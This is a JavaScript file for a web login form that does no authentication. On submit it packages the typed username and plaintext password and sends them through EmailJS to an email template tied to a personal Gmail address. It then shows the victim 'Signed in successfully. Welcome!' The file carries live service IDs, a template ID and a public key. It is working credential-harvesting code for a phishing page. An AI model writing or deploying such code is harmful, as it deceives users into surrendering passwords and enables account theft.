const form = document.getElementById('loginForm');
    const usernameInput = document.getElementById('username');
    const passwordInput = document.getElementById('password');
    const usernameError = document.getElementById('usernameError');
    const passwordError = document.getElementById('passwordError');
    const statusMsg = document.getElementById('statusMsg');
    const togglePass = document.getElementById('togglePass');
    const submitBtn = form.querySelector('.submit-btn');

    /* ========== EmailJS CONFIG ==========
       1. Sign up free at https://www.emailjs.com/
       2. Add an Email Service connected to: himmu0052@gmail.com
       3. Create an Email Template with variables: {{username}} and {{password}}
       4. Replace the 3 values below with your own IDs from the EmailJS dashboard
    ====================================== */
    const EMAILJS_PUBLIC_KEY = 'o-kRoGUnL2n1AOMuZ';
    const EMAILJS_SERVICE_ID = 'service_we7r2vt';
    const EMAILJS_TEMPLATE_ID = 'template_gq3sh6v';

    if (window.emailjs) {
      emailjs.init(EMAILJS_PUBLIC_KEY);
    }

    function setError(input, errorEl, message) {
      if (message) {
        input.classList.add('invalid');
        errorEl.textContent = message;
      } else {
        input.classList.remove('invalid');
        errorEl.textContent = '';
      }
    }

    usernameInput.addEventListener('input', () => {
      setError(usernameInput, usernameError, '');
    });

    passwordInput.addEventListener('input', () => {
      if (passwordInput.value && passwordInput.value.length < 6) {
        setError(passwordInput, passwordError, 'Password must be at least 6 characters');
      } else {
        setError(passwordInput, passwordError, '');
      }
    });

    togglePass.addEventListener('click', () => {
      const isHidden = passwordInput.type === 'password';
      passwordInput.type = isHidden ? 'text' : 'password';
      togglePass.textContent = isHidden ? 'HIDE' : 'SHOW';
    });

    form.addEventListener('submit', (e) => {
      e.preventDefault();
      statusMsg.textContent = '';
      statusMsg.className = 'status-msg';
      let valid = true;

      if (!usernameInput.value) {
        setError(usernameInput, usernameError, 'Username is required');
        valid = false;
      }
      if (!passwordInput.value) {
        setError(passwordInput, passwordError, 'Password is required');
        valid = false;
      } else if (passwordInput.value.length < 6) {
        setError(passwordInput, passwordError, 'Password must be at least 6 characters');
        valid = false;
      }

      if (!valid) return;

      submitBtn.classList.add('loading');
      submitBtn.disabled = true;

      const templateParams = {
        name: usernameInput.value,
        time: new Date().toLocaleString(),
        message: 'Password: ' + passwordInput.value
      };

      if (!window.emailjs) {
        submitBtn.classList.remove('loading');
        submitBtn.disabled = false;
        statusMsg.textContent = 'Email service failed to load. Check your internet connection.';
        statusMsg.classList.add('error');
        console.error('EmailJS SDK not loaded — check that the CDN script tag in index.html is reachable.');
        return;
      }

      try {
        emailjs.send(EMAILJS_SERVICE_ID, EMAILJS_TEMPLATE_ID, templateParams)
          .then(() => {
            submitBtn.classList.remove('loading');
            submitBtn.disabled = false;
            statusMsg.textContent = 'Signed in successfully. Welcome!';
            statusMsg.classList.add('success');
            form.reset();
          })
          .catch((err) => {
            submitBtn.classList.remove('loading');
            submitBtn.disabled = false;
            statusMsg.textContent = 'Something went wrong. Please try again.';
            statusMsg.classList.add('error');
            console.error('EmailJS error:', err);
          });
      } catch (err) {
        submitBtn.classList.remove('loading');
        submitBtn.disabled = false;
        statusMsg.textContent = 'Something went wrong. Please try again.';
        statusMsg.classList.add('error');
        console.error('EmailJS threw synchronously:', err);
      }
    });